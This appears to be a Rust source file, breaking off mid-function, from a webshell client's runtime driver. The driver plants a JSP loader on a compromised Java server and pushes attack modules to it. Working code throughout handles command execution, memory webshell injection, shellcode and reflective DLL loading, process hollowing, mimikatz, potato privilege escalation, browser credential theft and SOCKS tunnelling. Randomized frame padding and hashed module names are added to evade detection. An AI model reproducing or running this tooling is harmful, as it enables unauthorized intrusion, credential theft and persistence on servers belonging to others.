//! ws-next native runtime driver — protocol **WSNP v1**.
//!
//! * Transport-neutral UTF-8 JSON frames, carried inside whatever `TrafficCodec` the
//!   shell profile selects.
//! * The payload is a tiny JSP loader only. On the first request for a fresh server the
//!   driver sends the compiled dispatcher classes as one `WSN1` binary frame whose class
//!   entries are gzip-compressed; the JSP decompresses (`1f 8b` magic), defines them once
//!   and caches `WsRuntime.dispatch` in a static field. Each `call` carries a module's
//!   gzip-compressed class bytes (hex) the first time that module is used.

use std::collections::HashSet;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;

use async_trait::async_trait;
use flate2::write::GzEncoder;
use flate2::Compression;
use serde_json::{json, Value};

use ws_core::encoding::{b64_decode, b64_encode, decode_text};
use ws_core::{Result, WsError};

use crate::operation::{BasicInfo, FileEntry, Operation, OperationResult};
use crate::traits::{RuntimeDriver, ShellClient};

/// Compiled runtime dispatcher classes sent in the `WSN1` bootstrap frame.
pub const RUNTIME_CLASSES: &[(&str, &[u8])] = &[
    (
        "zq7kx/WsRuntime.class",
        include_bytes!("../../../../assets/runtime/java/classes/zq7kx/WsRuntime.class"),
    ),
    (
        "zq7kx/WsRuntime$Json.class",
        include_bytes!("../../../../assets/runtime/java/classes/zq7kx/WsRuntime$Json.class"),
    ),
    (
        "zq7kx/WsRuntime$WsClassLoader.class",
        include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/WsRuntime$WsClassLoader.class"
        ),
    ),
    (
        "zq7kx/Wb64.class",
        include_bytes!("../../../../assets/runtime/java/classes/zq7kx/Wb64.class"),
    ),
    (
        "zq7kx/WsDispatchBridge.class",
        include_bytes!("../../../../assets/runtime/java/classes/zq7kx/WsDispatchBridge.class"),
    ),
];

fn gzip_bytes(data: &[u8]) -> Vec<u8> {
    use std::io::Write as _;
    let mut gz = GzEncoder::new(Vec::new(), Compression::best());
    gz.write_all(data).expect("gzip java runtime bytes");
    gz.finish().expect("finish gzip java runtime bytes")
}

/// Binary bootstrap frame: 4-byte bind-key-derived magic, u32 count, then per class
/// `u32 name_len(0) || u32 class_len || gzip(class)`. Sent once per fresh server.
fn xorshift32(mut x: u32) -> u32 {
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    x
}

pub fn runtime_bootstrap_bundle(magic: [u8; 4]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(&magic);
    out.extend_from_slice(&(RUNTIME_CLASSES.len() as u32).to_be_bytes());
    let mut seed = u32::from_be_bytes(magic) ^ 0x9e37_79b9;
    for (_rel, bytes) in RUNTIME_CLASSES {
        let gz = gzip_bytes(bytes);
        // Entry names are ignored by the loader; send randomized padding names instead of
        // empty fields so frame bytes are not identical across sessions/payloads.
        seed = xorshift32(seed);
        let name_len = 1 + (seed as usize % 7);
        let mut name = Vec::with_capacity(name_len);
        for _ in 0..name_len {
            seed = xorshift32(seed);
            name.push((seed >> 16) as u8);
        }
        out.extend_from_slice(&(name.len() as u32).to_be_bytes());
        out.extend_from_slice(&name);
        out.extend_from_slice(&(gz.len() as u32).to_be_bytes());
        out.extend_from_slice(&gz);
    }
    out
}

#[derive(Debug)]
pub struct RuntimeModule {
    /// Protocol module name (`cmdexec`, `fileman`, ...).
    pub name: &'static str,
    /// Fully qualified Java class name.
    pub class: &'static str,
    /// Compiled class bytes shipped inside the first `call` frame for this module.
    pub bytes: &'static [u8],
    /// Asset names this module needs at runtime (uploaded via the `asset` op instead of
    /// being inlined into the module class file).
    pub assets: &'static [&'static str],
}

const NATIVE_ASSET: &str = "lib64.dat";

/// Bundled runtime assets uploaded once per server through the `asset` op instead of being
/// inlined into every module's class file (keeps module class bytes small).
pub(crate) fn bundled_asset_bytes(name: &str) -> &'static [u8] {
    match name {
        "lib64.dat" => {
            include_bytes!("../../../../assets/runtime/java/native/wsnext_native_x64.dll")
        }
        "s64.dat" => include_bytes!("../../../../assets/runtime/java/modassets/stub64.bin"),
        "s32.dat" => include_bytes!("../../../../assets/runtime/java/modassets/stub32.bin"),
        "i64.dat" => {
            include_bytes!("../../../../assets/runtime/java/modassets/InvokeAssembly-64.exe")
        }
        "i32.dat" => {
            include_bytes!("../../../../assets/runtime/java/modassets/InvokeAssembly-32.exe")
        }
        "pf.dat" => {
            include_bytes!(
                "../../../../assets/runtime/java/classes/zq7kx/ProfileMemshellFilter.class"
            )
        }
        "d1.dat" => {
            include_bytes!("../../../../assets/runtime/java/modassets/dcompotato_x64.dll")
        }
        "c1.dat" => {
            include_bytes!("../../../../assets/runtime/java/modassets/coercedpotato_x64.dll")
        }
        "wcmd.dat" => {
            include_bytes!("../../../../assets/runtime/java/modassets/wsnext_wcmd_x64.exe")
        }
        _ => &[],
    }
}

/// All asset names known to the driver (for tests and diagnostics).
pub const BUNDLED_ASSET_NAMES: &[&str] = &[
    "lib64.dat",
    "s64.dat",
    "s32.dat",
    "i64.dat",
    "i32.dat",
    "pf.dat",
    "d1.dat",
    "c1.dat",
    "wcmd.dat",
];

/// Opaque wire identifier for a canonical module name (FNV-1a 32-bit hex).
/// Keeps plaintext module names out of requests; the target treats it as a map key.
pub fn wire_module_id(module: &str) -> String {
    let mut h: u32 = 2_166_136_261;
    for b in module.as_bytes() {
        h ^= *b as u32;
        h = h.wrapping_mul(16_777_619);
    }
    h ^= h >> 16;
    format!("{:08x}", h)
}

const MODULES: &[RuntimeModule] = &[
    RuntimeModule {
        name: "info",
        class: "zq7kx.modules.Info",
        bytes: include_bytes!("../../../../assets/runtime/java/classes/zq7kx/modules/Info.class"),
        assets: &[],
    },
    RuntimeModule {
        name: "cmdexec",
        class: "zq7kx.modules.CmdExec",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/CmdExec.class"
        ),
        assets: &["wcmd.dat"],
    },
    RuntimeModule {
        name: "fileman",
        class: "zq7kx.modules.FileMan",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/FileMan.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "interactive_shell",
        class: "zq7kx.modules.InteractiveShell",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/InteractiveShell.class"
        ),
        assets: &["wcmd.dat"],
    },
    RuntimeModule {
        name: "tcp_proxy",
        class: "zq7kx.modules.TcpProxy",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/TcpProxy.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "zip",
        class: "zq7kx.modules.ZipModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/ZipModule.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "database",
        class: "zq7kx.modules.DatabaseModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/DatabaseModule.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "coderunner",
        class: "zq7kx.modules.CodeRunner",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/CodeRunner.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "classloader",
        class: "zq7kx.modules.ClassLoaderModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/ClassLoaderModule.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "jvm_process",
        class: "zq7kx.modules.JvmProcess",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/JvmProcess.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "taskmanager",
        class: "zq7kx.modules.TaskManagerModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/TaskManagerModule.class"
        ),
        assets: &[NATIVE_ASSET],
    },
    RuntimeModule {
        name: "memoryspider",
        class: "zq7kx.modules.MemorySpider",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/MemorySpider.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "bof",
        class: "zq7kx.modules.BofModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/BofModule.class"
        ),
        assets: &[NATIVE_ASSET],
    },
    RuntimeModule {
        name: "reflective_dll",
        class: "zq7kx.modules.ReflectiveDllModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/ReflectiveDllModule.class"
        ),
        assets: &[NATIVE_ASSET],
    },
    RuntimeModule {
        name: "shellcode",
        class: "zq7kx.modules.ShellcodeModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/ShellcodeModule.class"
        ),
        assets: &[NATIVE_ASSET, "s64.dat", "s32.dat", "i64.dat", "i32.dat"],
    },
    RuntimeModule {
        name: "memshell",
        class: "zq7kx.modules.MemshellModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/MemshellModule.class"
        ),
        assets: &["pf.dat"],
    },
    RuntimeModule {
        name: "tokenmanager",
        class: "zq7kx.modules.TokenManagerModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/TokenManagerModule.class"
        ),
        assets: &[NATIVE_ASSET, "d1.dat", "c1.dat"],
    },
    RuntimeModule {
        name: "screen",
        class: "zq7kx.modules.ScreenModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/ScreenModule.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "portscan",
        class: "zq7kx.modules.PortScanModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/PortScanModule.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "socks5",
        class: "zq7kx.modules.Socks5Module",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/Socks5Module.class"
        ),
        assets: &[],
    },
    RuntimeModule {
        name: "avscan",
        class: "zq7kx.modules.AvScanModule",
        bytes: include_bytes!(
            "../../../../assets/runtime/java/classes/zq7kx/modules/AvScanModule.class"
        ),
        assets: &[],
    },
];

/// Look up a bundled runtime module by protocol name.
pub fn runtime_module(name: &str) -> Option<&'static RuntimeModule> {
    let proto = canonical_module_name(name);
    MODULES.iter().find(|m| m.name == proto)
}

/// Map backend/plugin-facing module aliases onto bundled protocol module names.
pub fn canonical_module_name(name: &str) -> &str {
    match name {
        "filemanager" => "fileman",
        "zip_list" | "zip_compress" | "zip_extract" => "zip",
        "taskmanager_linux" | "taskmanager_win_x64" | "taskmanager_win_x86" | "process_list" => {
            "taskmanager"
        }
        "bof_x64" | "bof_x86" => "bof",
        "reflective_dll_x64" | "reflective_dll_x86" => "reflective_dll",
        "peexec" => "reflective_dll",
        "shellcode_loader" | "shellcode_module" | "asmload" | "asm_load" | "jna" => "shellcode",
        "class_loader" | "nclassloader" | "jar_loader" | "jarloader" | "classloader_module" => {
            "classloader"
        }
        "memshell_inject" | "filter_shell" => "memshell",
        "ghostshell" | "ghost_webshell" | "ghostwebshell" => "ghostwebshell",
        "screenshot" => "screen",
        "token_manager" | "tokenmanager" | "elevated_context" | "elevation" => "tokenmanager",
        "port_scan" | "port_scanner" => "portscan",
        "socks" | "socks_proxy" => "socks5",
        "av_scan" | "shell_avscan" | "shellavscan" | "av_scanner" => "avscan",
        "eval_code" | "csharp_eval" | "cs_eval" | "cs_evalcode" => "evalcode",
        "policy_probe" | "applocker_probe" | "applocker" => "policyprobe",
        "listmachinekey" | "list_machine_key" | "machine_key" => "machinekey",
        "enum_database_conn" | "enumdbconn" | "enum_databaseconn" | "enum_db_conn" => {
            "enumdatabaseconn"
        }
        "oa_kingdee" | "kingdee_k3" => "kingdee",
        "sharp_web" | "browsercred" | "browser_cred" => "sharpweb",
        "process_ghost"
        | "process_ghosting"
        | "pe_ghost"
        | "execute_pe_ghost"
        | "process_herpaderp"
        | "process_herpaderping"
        | "herpaderp"
        | "pe_transacted"
        | "execute_pe_transacted"
        | "process_hollow"
        | "process_hollowing"
        | "hollow"
        | "execute_pe_hollow"
        | "scrunner"
        | "inline_sc"
        | "inline_scrunner"
        | "execute_inline_sc" => "process_inject",
        "postex_presets" | "post_presets" | "preset" => "presets",
        other => other,
    }
}

/// Resolve an alias module/method pair into the canonical protocol module and method.
pub fn normalize_module_call<'a>(module: &'a str, method: &'a str) -> (&'a str, &'a str) {
    let (proto, default_method) = match module {
        "filemanager" => ("fileman", None),
        "zip_list" => ("zip", Some("list")),
        "zip_compress" => ("zip", Some("compress")),
        "zip_extract" => ("zip", Some("extract")),
        "database" => ("database", Some("query")),
        "taskmanager"
        | "taskmanager_linux"
        | "taskmanager_win_x64"
        | "taskmanager_win_x86"
        | "process_list" => (
            "taskmanager",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "list" => "list",
                _ => method,
            }),
        ),
        "bof" | "bof_x64" | "bof_x86" => (
            "bof",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "inject" | "bof" => "run",
                _ => method,
            }),
        ),
        "reflective_dll" | "reflective_dll_x64" | "reflective_dll_x86" | "peexec" => (
            "reflective_dll",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "inject" => "run",
                _ => method,
            }),
        ),
        "shellcode" | "shellcode_loader" | "shellcode_module" | "asmload" | "asm_load" | "jna" => (
            "shellcode",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "load" | "loadasmbin" | "inject" => "run",
                "injectpid" | "inject_pid" => "injectPid",
                _ => method,
            }),
        ),
        "memoryspider" => ("memoryspider", Some("scan")),
        "mimikatz" => (
            "mimikatz",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" => "run",
                _ => method,
            }),
        ),
        "screen" | "screenshot" => (
            "screen",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "screenshot" => "capture",
                _ => method,
            }),
        ),
        "portscan" | "port_scan" | "port_scanner" => (
            "portscan",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "portscan" => "scan",
                _ => method,
            }),
        ),
        "http_proxy" | "httpproxy" | "http_proxy_server" => (
            "http_proxy",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" => "start",
                _ => method,
            }),
        ),
        "socks5" | "socks" | "socks_proxy" => (
            "socks5",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" => "start",
                _ => method,
            }),
        ),
        "avscan" | "av_scan" | "shell_avscan" | "shellavscan" | "av_scanner" => (
            "avscan",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "scan" | "avscan" => "scan",
                _ => method,
            }),
        ),
        "classloader" | "class_loader" | "nclassloader" | "jar_loader" | "jarloader"
        | "classloader_module" => (
            "classloader",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" => "invoke",
                "run" | "execute" | "call" => "invoke",
                "load" | "define" => "define",
                "loadjar" | "load_jar" | "jar" | "definejar" | "define_jar" => "loadJar",
                _ => method,
            }),
        ),
        "tokenmanager" | "token_manager" | "elevated_context" | "elevation" => (
            "tokenmanager",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "start" | "elevate" | "context" => "prepare",
                "release_elevated_context" | "stop" => "release",
                _ => method,
            }),
        ),
        "ghostshell" | "ghost_webshell" | "ghostwebshell" => (
            "ghostwebshell",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" => "addShell",
                _ => method,
            }),
        ),
        "memshell" | "memshell_inject" | "filter_shell" => (
            "memshell",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" => "inject",
                _ => method,
            }),
        ),
        "evalcode" | "eval_code" | "csharp_eval" | "cs_eval" | "cs_evalcode" => (
            "evalcode",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "eval" | "invoke" => "run",
                _ => method,
            }),
        ),
        "policyprobe" | "policy_probe" | "applocker_probe" | "applocker" => (
            "policyprobe",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "execute" => "probe",
                _ => method,
            }),
        ),
        "machinekey" | "listmachinekey" | "list_machine_key" | "machine_key" => (
            "machinekey",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" => "list",
                _ => method,
            }),
        ),
        "enumdatabaseconn" | "enum_database_conn" | "enumdbconn" | "enum_databaseconn"
        | "enum_db_conn" => (
            "enumdatabaseconn",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "scan" | "list" => "run",
                _ => method,
            }),
        ),
        "kingdee" | "oa_kingdee" | "kingdee_k3" => (
            "kingdee",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "list" => "getdb",
                _ => method,
            }),
        ),
        "sharpweb" | "sharp_web" | "browsercred" | "browser_cred" => (
            "sharpweb",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "scan" => "run",
                _ => method,
            }),
        ),
        "process_inject" => (
            "process_inject",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "run" => "run",
                _ => method,
            }),
        ),
        "process_ghost" | "process_ghosting" | "pe_ghost" | "execute_pe_ghost" => {
            ("process_inject", Some("ghost"))
        }
        "process_herpaderp"
        | "process_herpaderping"
        | "herpaderp"
        | "pe_transacted"
        | "execute_pe_transacted" => ("process_inject", Some("herpaderp")),
        "process_hollow" | "process_hollowing" | "hollow" | "execute_pe_hollow" => {
            ("process_inject", Some("hollow"))
        }
        "scrunner" => ("process_inject", Some("scrunner")),
        "inline_sc" | "inline_scrunner" | "execute_inline_sc" => ("process_inject", Some("inline")),
        "presets" | "postex_presets" | "post_presets" | "preset" => (
            "presets",
            Some(match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "run" | "execute" => "execute",
                _ => method,
            }),
        ),
        other => (other, None),
    };
    let method_mapped = matches!(
        module,
        "process_list"
            | "taskmanager"
            | "taskmanager_linux"
            | "taskmanager_win_x64"
            | "taskmanager_win_x86"
            | "avscan"
            | "av_scan"
            | "shell_avscan"
            | "shellavscan"
            | "av_scanner"
            | "bof"
            | "bof_x64"
            | "bof_x86"
            | "reflective_dll"
            | "reflective_dll_x64"
            | "reflective_dll_x86"
            | "peexec"
            | "shellcode"
            | "shellcode_loader"
            | "shellcode_module"
            | "asmload"
            | "asm_load"
            | "jna"
            | "memshell"
            | "memshell_inject"
            | "filter_shell"
            | "ghostshell"
            | "ghost_webshell"
            | "ghostwebshell"
            | "mimikatz"
            | "http_proxy"
            | "httpproxy"
            | "http_proxy_server"
            | "evalcode"
            | "eval_code"
            | "csharp_eval"
            | "cs_eval"
            | "cs_evalcode"
            | "policyprobe"
            | "policy_probe"
            | "applocker_probe"
            | "applocker"
            | "machinekey"
            | "listmachinekey"
            | "list_machine_key"
            | "machine_key"
            | "enumdatabaseconn"
            | "enum_database_conn"
            | "enumdbconn"
            | "enum_databaseconn"
            | "enum_db_conn"
            | "kingdee"
            | "oa_kingdee"
            | "kingdee_k3"
            | "sharpweb"
            | "sharp_web"
            | "browsercred"
            | "browser_cred"
            | "process_inject"
            | "process_ghost"
            | "process_ghosting"
            | "pe_ghost"
            | "execute_pe_ghost"
            | "process_herpaderp"
            | "process_herpaderping"
            | "herpaderp"
            | "pe_transacted"
            | "execute_pe_transacted"
            | "process_hollow"
            | "process_hollowing"
            | "hollow"
            | "execute_pe_hollow"
            | "scrunner"
            | "inline_sc"
            | "inline_scrunner"
            | "execute_inline_sc"
            | "presets"
            | "postex_presets"
            | "post_presets"
            | "preset"
    );
    let resolved_method = match default_method {
        Some(default) if method_mapped || method.is_empty() || method == "handle" => default,
        _ => method,
    };
    (proto, resolved_method)
}

/// List bundled module names.
pub fn runtime_module_names() -> Vec<&'static str> {
    MODULES.iter().map(|m| m.name).collect()
}

fn resp_error(resp: &Value) -> WsError {
    let code = resp
        .get("code")
        .and_then(|v| v.as_str())
        .unwrap_or("UNKNOWN");
    let err = resp.get("err").and_then(|v| v.as_str()).unwrap_or("");
    WsError::Session(format!("ws runtime error {code}: {err}"))
}

fn is_ok(resp: &Value) -> bool {
    resp.get("ok").and_then(|v| v.as_bool()) == Some(true)
}

fn decode_cmd_output(client: &ShellClient, data: &Value) -> String {
    for key in ["outputBase64", "outputBytes"] {
        if let Some(b64) = data
            .get(key)
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            if let Ok(bytes) = b64_decode(b64) {
                return decode_text(&bytes, client.profile.encoding);
            }
        }
    }
    data.get("stdout").map(as_text).unwrap_or_default()
}

/// Maximum raw bytes per `asset` op chunk (compressed payload, base64-encoded on the wire).
fn asset_chunk_bytes(client: &ShellClient) -> usize {
    let cap = client.profile.chunk.upload_bytes;
    cap.clamp(16 * 1024, 96 * 1024)
}

/// Maximum raw bytes per `fileman write` chunk when staging a large memfile on the target.
fn shellcode_chunk_bytes(client: &ShellClient) -> usize {
    let cap = client.profile.chunk.upload_bytes;
    cap.clamp(32 * 1024, 256 * 1024)
}

fn as_text(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        other => other.to_string(),
    }
}

const MYSQL_DRIVER_JAR: &[u8] = include_bytes!("../../../../assets/payloads/lib/java/mysql.jar");
const POSTGRES_DRIVER_JAR: &[u8] =
    include_bytes!("../../../../assets/payloads/lib/java/postgresql-42.7.3.jar");
const H2_DRIVER_JAR: &[u8] = include_bytes!("../../../../assets/payloads/lib/java/h2-1.3.176.jar");
const MSSQL_DRIVER_JAR: &[u8] =
    include_bytes!("../../../../assets/payloads/lib/java/mssql-jdbc-12.8.1.jre8.jar");
const JTDS_DRIVER_JAR: &[u8] =
    include_bytes!("../../../../assets/payloads/lib/java/jtds-1.2.8.jar");
const SQLJDBC41_DRIVER_JAR: &[u8] =
    include_bytes!("../../../../assets/payloads/lib/java/sqljdbc41.jar");
const ORACLE_DRIVER_JAR: &[u8] = include_bytes!("../../../../assets/payloads/lib/java/ojdbc5.jar");

/// WSNP v1 driver: every call is a single JSON frame round-trip.
#[derive(Default)]
pub struct WsDriver {
    loaded: Mutex<HashSet<String>>,
    sent_driver_jars: Mutex<HashSet<String>>,
    sent_assets: Mutex<HashSet<String>>,
    /// Whether the first (WSN1-framed) request for this session has succeeded.
    bootstrapped: AtomicBool,
}

impl WsDriver {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn loaded_modules(&self) -> Vec<String> {
        let mut v: Vec<String> = self
            .loaded
            .lock()
            .map(|g| g.iter().cloned().collect())
            .unwrap_or_default();
        v.sort();
        v
    }

    fn mark_loaded(&self, module: &str, loaded: bool) {
        if let Ok(mut set) = self.loaded.lock() {
            if loaded {
                set.insert(module.to_string());
            } else {
                set.remove(module);
            }
        }
    }

    async fn send_json(
        &self,
        client: &ShellClient,
        req: &Value,
        allow_retry: bool,
    ) -> Result<Value> {
        let payload = serde_json::to_vec(req)?;
        let magic =
            ws_traffic::payload_frame_magic(&client.codec.effective_bind_key(&client.codec_ctx));
        let mut framed_now = false;
        let send = |data: Vec<u8>| async move {
            if allow_retry {
                client.roundtrip(&data).await
            } else {
                client.roundtrip_once(&data).await
            }
        };
        let mut response = if self.bootstrapped.load(Ordering::Relaxed) {
            send(payload.clone()).await?
        } else {
            // First request of the session: merge the WSN1 bootstrap frame with the JSON
            // request so a fresh server handles both in a single round-trip.
            framed_now = true;
            let mut framed = runtime_bootstrap_bundle(magic);
            framed.extend_from_slice(&payload);
            send(framed).await?
        };
        if response.is_empty() {
            if framed_now {
                return Err(WsError::Session("empty ws runtime response".to_string()));
            }
            // Server may have restarted since the last request: re-send with the WSN1 bundle.
            let mut framed = runtime_bootstrap_bundle(magic);
            framed.extend_from_slice(&payload);
            response = send(framed).await?;
        }
        if response.is_empty() {
            return Err(WsError::Session("empty ws runtime response".to_string()));
        }
        self.bootstrapped.store(true, Ordering::Relaxed);
        serde_json::from_slice(&response)
            .map_err(|e| WsError::Session(format!("invalid ws runtime response: {e}")))
    }

    async fn ping(&self, client: &ShellClient) -> Result<Value> {
        let resp = self
            .send_json(client, &json!({"v":1,"id":"ping","op":"ping"}), true)
            .await?;
        if is_ok(&resp) {
            Ok(resp.get("data").cloned().unwrap_or(Value::Null))
        } else {
            Err(resp_error(&resp))
        }
    }

    /// Call `module.method(args)`; the module class bytes ride along on the first call
    /// for that module (or again if the runtime reports the module is unknown).
    pub async fn call(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
    ) -> Result<Value> {
        self.call_inner(client, id, module, method, args, true)
            .await
    }

    /// Internal call implementation. `stage_memfile` is false for the helper `fileman write`
    /// requests issued while staging a memfile, so staging never recurses into itself.
    async fn call_inner(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
        stage_memfile: bool,
    ) -> Result<Value> {
        let (module, method) = normalize_module_call(module, method);
        let def = runtime_module(module).ok_or_else(|| {
            WsError::NotFound(format!(
                "runtime module not bundled in this client: {module} (available: {})",
                runtime_module_names().join(", ")
            ))
        })?;
        let args = normalize_module_args(module, args);
        let args = if module == "database" {
            self.inject_driver_jar(args, method)
        } else {
            args
        };
        // Like Godzilla's `execCommand`: command execution gets a single attempt so a lost
        // response over a load balancer cannot execute the command twice.
        let allow_retry = !(module == "cmdexec" && method.eq_ignore_ascii_case("exec"));
        if !def.assets.is_empty() {
            self.ensure_assets(client, def.assets, allow_retry).await?;
        }
        let args = if stage_memfile && (module == "shellcode" || module == "classloader") {
            self.stage_large_shellcode_input(client, args).await?
        } else {
            args
        };
        for attempt in 0..2 {
            let include_data = attempt == 1 || !self.loaded_modules().iter().any(|m| m == module);
            let mut req = json!({
                "v": 1,
                "id": id,
                "op": "call",
                "module": wire_module_id(module),
                "method": method,
                "args": args,
            });
            if include_data {
                req["data"] = Value::String(hex::encode(gzip_bytes(def.bytes)));
            }
            let resp = self.send_json(client, &req, allow_retry).await?;
            if is_ok(&resp) {
                self.mark_loaded(module, true);
                return Ok(resp.get("data").cloned().unwrap_or(Value::Null));
            }
            let code = resp.get("code").and_then(|v| v.as_str()).unwrap_or("");
            if code == "MODULE_NOT_FOUND" && !include_data {
                self.mark_loaded(module, false);
                continue;
            }
            if code == "MODULE_NOT_FOUND" && module == "tokenmanager" {
                let err = resp.get("err").and_then(|v| v.as_str()).unwrap_or("");
                return Err(WsError::Session(format!(
                    "目标 Shell 运行时过旧，缺少 tokenmanager 模块（当前 JSP/JVM 仍在使用旧版 WsRuntime）。请用当前版本重新生成并覆盖目标 JSP/载荷（内容变化触发 Tomcat 重载），或重启目标 Tomcat/JVM 后重连再试。原始错误: {err}"
                )));
            }
            return Err(resp_error(&resp));
        }
        Err(WsError::Session(format!(
            "runtime module load failed: {module}"
        )))
    }

    /// Upload runtime assets (native helper DLL, PE stubs, .NET host) that have not been sent
    /// on this session yet. Assets travel gzip-compressed through the `asset` op, split into
    /// chunks no larger than `asset_chunk_bytes` so no single request carries the whole blob.
    async fn ensure_assets(
        &self,
        client: &ShellClient,
        names: &[&str],
        allow_retry: bool,
    ) -> Result<()> {
        for name in names {
            let already = self
                .sent_assets
                .lock()
                .map(|set| set.contains(*name))
                .unwrap_or(false);
            if already {
                continue;
            }
            let bytes = bundled_asset_bytes(name);
            if bytes.is_empty() {
                return Err(WsError::NotFound(format!("bundled asset missing: {name}")));
            }
            let mut gz = GzEncoder::new(Vec::new(), Compression::default());
            std::io::Write::write_all(&mut gz, bytes)?;
            let compressed = gz.finish()?;
            let chunk_size = asset_chunk_bytes(client);
            let mut offset = 0usize;
            while offset < compressed.len() || (compressed.is_empty() && offset == 0) {
                let end = (offset + chunk_size).min(compressed.len());
                let is_last = end >= compressed.len();
                let req = json!({
                    "v": 1,
                    "id": "asset",
                    "op": "asset",
                    "name": name,
                    "chunk": true,
                    "gz": true,
                    "offset": offset,
                    "last": is_last,
                    "data": b64_encode(&compressed[offset..end]),
                });
                let resp = self.send_json(client, &req, allow_retry).await?;
                if !is_ok(&resp) {
                    return Err(resp_error(&resp));
                }
                if is_last {
                    break;
                }
                offset = end;
            }
            if let Ok(mut set) = self.sent_assets.lock() {
                set.insert((*name).to_string());
            }
        }
        Ok(())
    }

    /// For `shellcode` calls, if the encoded input exceeds `SHELLCODE_INLINE_MAX`, stage the
    /// decoded bytes on the target as a memfile and replace the inline field with `memfile`.
    async fn stage_large_shellcode_input(
        &self,
        client: &ShellClient,
        args: Value,
    ) -> Result<Value> {
        const SHELLCODE_INLINE_MAX: usize = 64 * 1024;
        let Value::Object(mut obj) = args else {
            return Ok(args);
        };
        let candidate = [
            "shellcodeBase64",
            "peBase64",
            "assemblyBase64",
            "shellcodeHex",
            "jarBase64",
            "classBase64",
            "classHex",
        ]
        .iter()
        .find_map(|k| {
            obj.get(*k)
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
                .map(|s| (*k, s.trim().to_string()))
        });
        let Some((key, raw)) = candidate else {
            return Ok(Value::Object(obj));
        };
        let cleaned: String = raw.chars().filter(|c| !c.is_whitespace()).collect();
        let decoded = if key.ends_with("Hex") {
            match hex::decode(&cleaned) {
                Ok(b) => b,
                Err(_) => return Ok(Value::Object(obj)),
            }
        } else {
            match b64_decode(&cleaned) {
                Ok(b) => b,
                Err(_) => return Ok(Value::Object(obj)),
            }
        };
        if decoded.len() <= SHELLCODE_INLINE_MAX {
            return Ok(Value::Object(obj));
        }
        let chunk_size = shellcode_chunk_bytes(client);
        let memfile = self.stage_memfile(client, &decoded, chunk_size).await?;
        for k in [
            "shellcodeBase64",
            "payloadBase64",
            "scBase64",
            "base64",
            "peBase64",
            "assemblyBase64",
            "shellcodeHex",
            "peHex",
            "assemblyHex",
            "jarBase64",
            "classBase64",
            "classHex",
        ] {
            obj.remove(k);
        }
